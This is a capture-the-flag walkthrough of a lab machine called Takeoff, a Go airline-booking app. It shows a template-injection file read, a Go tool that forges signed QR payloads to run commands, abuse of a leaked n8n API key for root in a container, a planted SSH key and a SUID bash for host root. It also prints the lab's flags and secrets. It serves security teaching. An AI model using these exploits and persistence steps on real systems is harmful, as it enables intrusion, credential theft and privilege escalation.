# HTB Takeoff — Full Walkthrough

> Target: `10.129.22.146` (HTB)  
> Difficulty: Hard — Linux  
> Flags:
>
> - **User:** `caac599f83a5e4c896698772a71ec24d`
> - **Root:** `35005c2935a8b9b309f89d559d528191`

Takeoff is an HTB Airways booking application written in Go (Echo + templ + htmx). The intended chain is:

```
Web app booking
  -> SSTI in ticket notes (read /proc/self/environ)
  -> leak TICKET_VALIDATION_TOKEN + N8N_API_KEY
  -> forge HMAC-signed Gob QR code
  -> command execution as www-data
  -> n8n on 127.0.0.1:5678 with leaked API key
  -> Execute Command node as container root
  -> /root in container bind-mounted to /home/kpark on host (user flag)
  -> SSH key for kpark planted via n8n
  -> SUID bash created via n8n in shared bind mount
  -> root on host
```

---

## 1. Recon

```bash
nmap -n -Pn -sC -sV -p- --min-rate 2000 10.129.22.146
```

Result:

```text
22/tcp open  ssh   OpenSSH 10.0p2 Debian 7+deb13u4
80/tcp open  http  nginx
```

The web server is an nginx reverse proxy in front of a Go Echo app:

```bash
curl -i http://10.129.22.146/
```

Notable headers and content:

```text
Server: nginx
X-Powered-By: Echo
Title: Book a Seat, See the World - HTB Airways Booking
```

The site is a fictional airline booking platform: search flights, pick seats, pay, download a QR boarding pass.

---

## 2. Create an Account and Book a Flight

Register a normal account:

```bash
curl -sS -c cookies.txt -b cookies.txt -X POST http://10.129.22.146/sign-up \
  --data 'name=Test%20Pilot&email=pilot1%40takeoff.htb&password=Password123%21&terms=on'
```

Log in:

```bash
curl -sS -i -c cookies.txt -b cookies.txt -X POST http://10.129.22.146/sign-in \
  --data 'email=pilot1%40takeoff.htb&password=Password123%21'
```

The session is a JWT stored in the `session_token` cookie.

Search for a flight:

```bash
curl -sS -b cookies.txt \
  'http://10.129.22.146/search/results?origin=HTB&destination=GLW&date=2026-11-02&pax=1&class=Coach'
```

This returns schedule IDs, e.g. `/schedules/5460`. Open it and pick any free seat:

```bash
curl -sS -b cookies.txt http://10.129.22.146/schedules/5460
```

Start the booking with `schedule_id` and a seat ID:

```bash
curl -sS -i -b cookies.txt -c cookies.txt -X POST http://10.129.22.146/book/start \
  --data 'schedule_id=5460&seat_ids=81'
```

The response redirects to `/book/<PNR>/passengers`. In this run the PNR was `UMYLEM`.

Submit passenger details:

```bash
curl -sS -i -b cookies.txt -c cookies.txt -X POST http://10.129.22.146/book/UMYLEM/passengers \
  --data 'full_name=Test+Pilot&dob=1990-05-05&id_type=passport&id_number=P1234567'
```

The payment page requires a saved card. Add one:

```bash
curl -sS -i -b cookies.txt -c cookies.txt -X POST http://10.129.22.146/payment-cards \
  --data 'pan=4242424242424242&cardholder_name=Test+Pilot&exp_month=12&exp_year=2028'
```

Then pay:

```bash
curl -sS -i -b cookies.txt -c cookies.txt -X POST http://10.129.22.146/book/UMYLEM/payment \
  --data 'payment_card_id=1'
```

The booking is now confirmed. The trip page is:

```text
/trips/UMYLEM
```

It contains a **ticket notes** form and a **PDF download** link:

```text
POST /tickets/UMYLEM/notes
GET  /tickets/UMYLEM/download
```

---

## 3. SSTI in Ticket Notes

Save a test note:

```bash
curl -sS -b cookies.txt -X POST http://10.129.22.146/tickets/UMYLEM/notes \
  --data-urlencode 'notes={{.}}'
```

The page renders the note literally, but downloading the ticket as PDF evaluates it as a Go template:

```bash
curl -sS -b cookies.txt http://10.129.22.146/tickets/UMYLEM/download -o ticket.pdf
pdftotext ticket.pdf -
```

The notes section contained the template result instead of `{{.}}`, confirming SSTI.

The template context type can be introspected. Submit:

```text
{{printf "%T" .}}
```

The PDF shows:

```text
*handlers.notesCtx
```

Printing the value shows the context:

```text
&{Request:0xc0000f4640 User:0xc00017ed80}
```

`.User` exposes the GORM user object (`ID`, `Name`, `Email`, `Phone`, `PasswordHash`, `LoyaltyPoints`, ...). More importantly, the context has a **`.File`** method that reads arbitrary files.

Read the process environment:

```text
{{.File "/proc/self/environ"}}
```

The PDF notes section then contains the environment. The file is NUL-separated, so PDF text extraction concatenates variables; read it in 50-byte slices to avoid line wrapping if needed:

```text
{{slice (.File "/proc/self/environ") 0 50}}
{{slice (.File "/proc/self/environ") 50 100}}
...
```

The important variables are:

```text
TICKET_VALIDATION_TOKEN=JvoSrD6DHjWwuwHMRPhElhOtCVH6h5sWuCjPh0WKmrAWAzYClpm2A1UikQQMfiAR
N8N_API_KEY=eyJhbGciOiJIUzI1NiIsInR5cCI6IkpXVCJ9...RwDUTt7IRDTD9xjc944ioBnth2fupQtsimazdzLzAOo
```

> These are per-instance secrets. They change after an instance reset.

At this point we have:

- arbitrary file read as `www-data` (via SSTI)
- the HMAC key used to sign ticket QR codes
- a valid n8n API key

---

## 4. Understanding the Ticket QR

Download the original PDF and extract the QR code:

```bash
curl -sS -b cookies.txt http://10.129.22.146/tickets/UMYLEM/download -o ticket.pdf
pdfimages -png ticket.pdf qrimg
zbarimg -q --raw qrimg-000.png > qr_orig.txt
```

Decode the base64:

```bash
python3 - <<'PY'
import base64
b = base64.b64decode(open('qr_orig.txt').read().strip())
print('len', len(b))
print('gob bytes:', b[:-32].hex())
print('hmac:', b[-32:].hex())
PY
```

The decoded payload is:

```text
gob_encoded_struct || HMAC-SHA256(gob_encoded_struct, TICKET_VALIDATION_TOKEN)
```

The Gob stream starts with:

```text
4e 10 00 1d 2a 67 6f 62 2e 56 65 72 69 66 79 ...
         *gob.VerifyTicketAuthenticity
```

The JSON data inside the Gob blob is:

```json
{
  "PNR": "UMYLEM",
  "Token": "d1247c1041c8707d92b00fde848da1c4",
  "Seat": "1A",
  "Passenger": "Test Pilot",
  "NotifyCmd": "check-in-notify --pnr UMYLEM --email pilot1@takeoff.htb"
}
```

`NotifyCmd` is executed by the check-in handler, but only after the HMAC has been verified.

### Gob encoding detail

The server decodes the Gob blob into an `interface{}`:

```go
var payload interface{}
gob.NewDecoder(r).Decode(&payload)
```

That means the stream must be encoded as an **interface value**, not as a concrete pointer. A normal `enc.Encode(&Ticket{...})` produces the wrong stream and the server responds:

```text
gob decode: gob: local interface type *interface {} can only be decoded from remote interface type; received concrete type VerifyTicketAuthenticity = struct { Data bytes; }
```

The correct encoding uses `gob.Register` plus `EncodeValue` on an interface reflect value.

### Minimal Go type

`forge/gob/gob.go`:

```go
package gob

type VerifyTicketAuthenticity struct {
	Data []byte
}
```

The package must be named `gob` so that `gob.Register` produces the type name `*gob.VerifyTicketAuthenticity`, matching the server.

---

## 5. Forging the QR and Getting RCE

`forge/forge.go`:

```go
package main

import (
	"bytes"
	"crypto/hmac"
	"crypto/sha256"
	"encoding/base64"
	"encoding/gob"
	"encoding/json"
	"flag"
	"fmt"
	"os"
	"reflect"

	tgob "forge/gob"
)

type Ticket struct {
	PNR       string `json:"PNR"`
	Token     string `json:"Token"`
	Seat      string `json:"Seat"`
	Passenger string `json:"Passenger"`
	NotifyCmd string `json:"NotifyCmd"`
}

func main() {
	pnr := flag.String("pnr", "UMYLEM", "PNR")
	token := flag.String("token", "d1247c1041c8707d92b00fde848da1c4", "ticket token")
	seat := flag.String("seat", "1A", "seat")
	pax := flag.String("pax", "Test Pilot", "passenger")
	cmd := flag.String("cmd", "id > /tmp/pwned", "NotifyCmd to execute")
	key := flag.String("key", os.Getenv("TICKET_VALIDATION_TOKEN"), "HMAC key")
	out := flag.String("out", "qr_forged.txt", "output file")
	flag.Parse()

	data, err := json.Marshal(Ticket{
		PNR: *pnr, Token: *token, Seat: *seat, Passenger: *pax, NotifyCmd: *cmd,
	})
	if err != nil {
		panic(err)
	}

	gob.Register(&tgob.VerifyTicketAuthenticity{})
	var i interface{} = &tgob.VerifyTicketAuthenticity{Data: data}

	var buf bytes.Buffer
	if err := gob.NewEncoder(&buf).EncodeValue(reflect.ValueOf(&i).Elem()); err != nil {
		panic(err)
	}

	mac := hmac.New(sha256.New, []byte(*key))
	mac.Write(buf.Bytes())
	payload := append(buf.Bytes(), mac.Sum(nil)...)
	enc := base64.StdEncoding.EncodeToString(payload)

	if err := os.WriteFile(*out, []byte(enc), 0644); err != nil {
		panic(err)
	}
	fmt.Printf("gob=%d b64=%d\n", buf.Len(), len(enc))
}
```

Create the module:

```bash
mkdir -p forge/gob
cd forge
go mod init forge
```

Build and forge a benign command:

```bash
TICKET_VALIDATION_TOKEN='JvoSrD6DHjWwuwHMRPhElhOtCVH6h5sWuCjPh0WKmrAWAzYClpm2A1UikQQMfiAR' \
  go run forge.go -cmd "id > /tmp/pwned; hostname >> /tmp/pwned" -out qr_benign.txt
```

The ticket must not already be checked in. Reset it with the authenticated endpoint:

```bash
curl -sS -b cookies.txt -X POST \
  http://10.129.22.146/api/check-in/reset/d1247c1041c8707d92b00fde848da1c4
```

Submit the forged QR:

```bash
curl -sS -X POST http://10.129.22.146/api/check-in \
  --data-urlencode "qr_data=$(cat qr_benign.txt)" \
  --data 'gate=WEB'
```

Response:

```json
{
  "decoded": {
    "PNR": "UMYLEM",
    "Token": "d1247c1041c8707d92b00fde848da1c4",
    "Seat": "1A",
    "Passenger": "Test Pilot",
    "NotifyCmd": "id > /tmp/pwned; hostname >> /tmp/pwned"
  },
  "status": "ok"
}
```

Confirm the command ran by reading the output file through the SSTI:

```text
{{.File "/tmp/pwned"}}
```

Result:

```text
uid=33(www-data) gid=33(www-data) groups=33(www-data)
takeoff.htb
```

We now have command execution as `www-data`.

### Repeatable command channel

Because the reset endpoint allows re-checking the ticket, the same forged QR can be reused as a one-shot command channel:

```bash
#!/bin/bash
# usage: ./run.sh 'shell command'
cd /tmp/opencode/htb
CMD="$1"
OUT="${2:-/tmp/cmdout}"
PAYLOAD="{ $CMD ; } > $OUT 2>&1"

TICKET_VALIDATION_TOKEN='JvoSrD6DHjWwuwHMRPhElhOtCVH6h5sWuCjPh0WKmrAWAzYClpm2A1UikQQMfiAR' \
  go run forge.go -cmd "$PAYLOAD" -out qr_cmd.txt >/dev/null

curl -sS -b cookies.txt -X POST \
  http://10.129.22.146/api/check-in/reset/d1247c1041c8707d92b00fde848da1c4 -o /dev/null

curl -sS -X POST http://10.129.22.146/api/check-in \
  --data-urlencode "qr_data=$(cat qr_cmd.txt)" \
  --data 'gate=WEB' -o /dev/null

# Read the command output through the SSTI file-read primitive
curl -sS -b cookies.txt -X POST http://10.129.22.146/tickets/UMYLEM/notes \
  --data-urlencode "notes={{.File \"$OUT\"}}" -o /dev/null
curl -sS -b cookies.txt http://10.129.22.146/tickets/UMYLEM/download -o t.pdf
pdftotext t.pdf - | sed -n '/^Notes$/,/^Scan QR/p'
```

---

## 6. Host Enumeration

Use the command channel for basic enumeration:

```text
id
hostname
uname -a
ss -lntp
ps aux --forest
```

Key findings:

- `127.0.0.1:5678` — n8n
- `127.0.0.1:3306` — MySQL container
- `127.0.0.1:3000` — internal app API
- Docker is running; n8n runs in a container as root
- `/home/kpark` is not readable by `www-data`

Process list showed:

```text
root ... node /usr/local/bin/n8n --disallow-code-generation-from-strings ...
root ... docker-proxy -host-ip 127.0.0.1 -host-port 5678 -container-ip 172.18.0.2 ...
```

The n8n API key recovered from `/proc/self/environ` works:

```bash
KEY='eyJhbGciOiJIUzI1NiIsInR5cCI6IkpXVCJ9...RwDUTt7IRDTD9xjc944ioBnth2fupQtsimazdzLzAOo'
curl -sS -H "X-N8N-API-KEY: $KEY" http://127.0.0.1:5678/api/v1/workflows
```

The workflow list reveals the owner project:

```text
Keith Park <kpark@takeoff.htb>
```

---

## 7. n8n Execute Command as Container Root

The n8n instance allows creating workflows through its public API. Create a workflow with a Webhook trigger and an Execute Command node.

`wf.json`:

```json
{
  "name": "Takeoff Lab",
  "nodes": [
    {
      "parameters": {"httpMethod": "POST", "path": "pwncmd", "responseMode": "lastNode"},
      "id": "wh1", "name": "Webhook", "type": "n8n-nodes-base.webhook",
      "typeVersion": 2, "position": [200, 300], "webhookId": "pwncmd"
    },
    {
      "parameters": {"command": "id; hostname; ls -la /root; cat /root/user.txt"},
      "id": "cmd1", "name": "Execute Command",
      "type": "n8n-nodes-base.executeCommand", "typeVersion": 1,
      "position": [420, 300]
    }
  ],
  "connections": {
    "Webhook": {"main": [[{"node": "Execute Command", "type": "main", "index": 0}]]}
  },
  "settings": {}
}
```

Create the workflow:

```bash
curl -sS -X POST \
  -H "X-N8N-API-KEY: $KEY" \
  -H "Content-Type: application/json" \
  --data-binary @wf.json \
  http://127.0.0.1:5678/api/v1/workflows
```

The response contains the workflow ID. Activate it:

```bash
curl -sS -X POST -H "X-N8N-API-KEY: $KEY" \
  http://127.0.0.1:5678/api/v1/workflows/<WORKFLOW_ID>/activate
```

Trigger the webhook:

```bash
curl -sS -X POST -H "Content-Type: application/json" -d '{}' \
  http://127.0.0.1:5678/webhook/pwncmd
```

The response is the command output. Example:

```json
{
  "exitCode": 0,
  "stdout": "uid=0(root) gid=0(root) groups=0(root)\nf1bfbbddcdd4\n...\n-rw-r----- 1 root kpark 33 ... user.txt\n---\ncaac599f83a5e4c896698772a71ec24d"
}
```

### Why this is host-relevant

Inside the n8n container, `/root` is bind-mounted from the host's `/home/kpark`:

```text
container /root  <-->  host /home/kpark
```

So files written or chmod'd under container `/root` affect the host user's home. The user flag was read directly from container `/root/user.txt` (host `/home/kpark/user.txt`):

```text
caac599f83a5e4c896698772a71ec24d
```

---

## 8. SSH as kpark

The n8n container is Alpine-based and has no `bash` or `curl`, but it has a shell and common BusyBox tools. Use the container root to install an SSH key for `kpark`.

Generate a key locally:

```bash
ssh-keygen -t ed25519 -f id_kpark -N ''
```

Create a workflow whose Execute Command node writes the public key into the shared home directory:

```text
mkdir -p /root/.ssh && \
echo 'ssh-ed25519 AAAAC3NzaC1lZDI1NTE5AAAAIHi2dUjn3mhJ3FZwLX0YFwnn0QMCAjwVMu76dhsx9+os root@kali' \
  > /root/.ssh/authorized_keys && \
chown -R 1001:1001 /root/.ssh && \
chmod 700 /root/.ssh && \
chmod 600 /root/.ssh/authorized_keys && \
ls -la /root/.ssh
```

Create, activate and trigger the workflow the same way as above. Then SSH in:

```bash
ssh -i id_kpark -o StrictHostKeyChecking=no kpark@10.129.22.146
```

Confirm:

```text
uid=1001(kpark) gid=1001(kpark) groups=1001(kpark)
takeoff.htb
```

The user flag is readable:

```bash
cat /home/kpark/user.txt
```

```text
caac599f83a5e4c896698772a71ec24d
```

---

## 9. Host Root with SUID Bash

The n8n container has no bash, but the host does. Copy the host's `/bin/bash` into the shared home directory from the SSH session:

```bash
cp /bin/bash /home/kpark/bash
ls -la /home/kpark/bash
md5sum /bin/bash /home/kpark/bash
```

From the container root, that file is `/root/bash`. Create another n8n workflow with:

```text
chown root:root /root/bash && chmod 4755 /root/bash && ls -la /root/bash
```

Create, activate and trigger it. The output shows the SUID bit:

```text
-rwsr-xr-x 1 root root ... /root/bash
```

Now execute it as `kpark`:

```bash
ssh -i id_kpark kpark@10.129.22.146 \
  "/home/kpark/bash -p -c 'id; cat /root/root.txt'"
```

Output:

```text
uid=1001(kpark) gid=1001(kpark) euid=0(root) groups=1001(kpark)
35005c2935a8b9b309f89d559d528191
```

Root flag:

```text
35005c2935a8b9b309f89d559d528191
```

---

## 10. Summary of Vulnerabilities

| Stage | Vulnerability |
|-------|---------------|
| Ticket notes | Server-Side Template Injection (Go `text/template`) in user-controlled notes, rendered on PDF download |
| Template context | `.File` method exposes arbitrary file reads to the template |
| Environment | Secrets stored in process environment and readable via `/proc/self/environ` |
| QR check-in | Gob-encoded ticket data is HMAC-signed but the key is leaked; `NotifyCmd` is executed |
| n8n | API key leaked; public API allows creating workflows with Execute Command, running as container root |
| Docker | Container `/root` bind-mounted to host `/home/kpark`, bridging container root and host user |
| Privilege escalation | SUID bash planted in the bind mount and executed on the host |

## 11. Flags

```text
User: caac599f83a5e4c896698772a71ec24d
Root: 35005c2935a8b9b309f89d559d528191
```
